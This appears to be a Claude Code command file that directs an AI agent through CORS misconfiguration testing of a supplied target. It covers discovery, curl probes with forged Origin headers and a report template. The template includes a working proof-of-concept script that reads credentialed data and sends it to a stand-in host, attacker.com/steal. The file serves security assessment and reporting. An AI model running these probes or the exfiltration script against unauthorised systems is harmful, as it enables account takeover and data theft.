# CORS — Cross-Origin Resource Sharing Misconfiguration

Target: $ARGUMENTS

Execute a full CORS misconfiguration assessment. Only confirmed exploitable findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "cors"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find endpoints that return CORS headers. Test the base URL and:
- All API endpoints (/api/, /v1/, /v2/, /graphql, /rest/)
- Auth endpoints (/auth, /login, /oauth, /token)
- User data endpoints (/profile, /account, /me, /user)
- Sensitive data endpoints (/admin, /dashboard, /settings)

---

## Phase 3 — Attack

### Test 1 — Arbitrary Origin Reflection
Send Origin header with attacker domain. Check if it's reflected in `Access-Control-Allow-Origin`:
```bash
curl -s -I -H "Origin: https://attacker.com" https://target.com/api/user | grep -i "access-control"
```
Vulnerable if response contains: `Access-Control-Allow-Origin: https://attacker.com`

### Test 2 — Null Origin
```bash
curl -s -I -H "Origin: null" https://target.com/api/user | grep -i "access-control"
```
Vulnerable if: `Access-Control-Allow-Origin: null`

### Test 3 — Subdomain of Target
```bash
curl -s -I -H "Origin: https://evil.target.com" https://target.com/api/user | grep -i "access-control"
curl -s -I -H "Origin: https://attacker.com.target.com" https://target.com/api/user | grep -i "access-control"
```

### Test 4 — Pre-domain Match Bypass
```bash
curl -s -I -H "Origin: https://target.com.attacker.com" https://target.com/api/user | grep -i "access-control"
curl -s -I -H "Origin: https://attackertarget.com" https://target.com/api/user | grep -i "access-control"
```

### Test 5 — HTTP Origin on HTTPS Endpoint
```bash
curl -s -I -H "Origin: http://target.com" https://target.com/api/user | grep -i "access-control"
```

### Test 6 — Wildcard with Credentials (most impactful)
```bash
curl -s -I -H "Origin: https://attacker.com" https://target.com/api/user | grep -iE "access-control-allow-origin|access-control-allow-credentials"
```
Critical if BOTH are present:
```
Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Credentials: true
```

### Test 7 — Pre-flight Check (OPTIONS)
```bash
curl -s -X OPTIONS -H "Origin: https://attacker.com" \
  -H "Access-Control-Request-Method: GET" \
  -H "Access-Control-Request-Headers: Authorization" \
  https://target.com/api/sensitive | grep -i "access-control"
```

### Test All Sensitive Endpoints
Loop through common API paths:
```bash
for endpoint in /api/me /api/user /api/profile /api/account /api/settings /api/admin /graphql; do
  echo -n "$endpoint: "
  curl -s -I -H "Origin: https://attacker.com" "https://target.com$endpoint" 2>/dev/null | grep -i "access-control-allow-origin"
done
```

---

## Phase 4 — Confirm

Only report if ALL of these are true:
1. `Access-Control-Allow-Origin` reflects arbitrary attacker origin (not just wildcard `*`)
2. `Access-Control-Allow-Credentials: true` is present
3. The endpoint returns sensitive data (auth tokens, PII, private data)

Wildcard `*` without credentials is not exploitable for stealing authenticated data.

---

## Phase 5 — Report

No confirmed exploitable CORS: print "No exploitable CORS misconfiguration on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# CORS Misconfiguration — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which endpoint, what data is accessible cross-origin}

## Vulnerable Endpoint
{URL}

## Proof of Concept

### Request
```bash
curl -s -I -H "Origin: https://attacker.com" {endpoint}
```

### Raw HTTP Request
```
GET /api/user HTTP/1.1
Host: target.com
Origin: https://attacker.com
```

### Response Headers (Confirming Misconfiguration)
```
Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Credentials: true
```

### Exploit PoC (HTML)
```html
<script>
fetch('https://target.com/api/user', {credentials: 'include'})
  .then(r => r.text())
  .then(d => fetch('https://attacker.com/steal?data=' + btoa(d)));
</script>
```

## Impact
{Concrete — any website can make credentialed requests to {endpoint} and read the victim's {data type}. If session cookies are used, this enables full account takeover.}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Maintain an explicit allowlist of trusted origins. Never reflect arbitrary Origin values. Never combine wildcard with Allow-Credentials.
```

---

## Phase 6 — Self-Update

Append new confirmed bypass techniques to C:\Users\Harikrishna_Valugond\.claude\commands\cors.md.
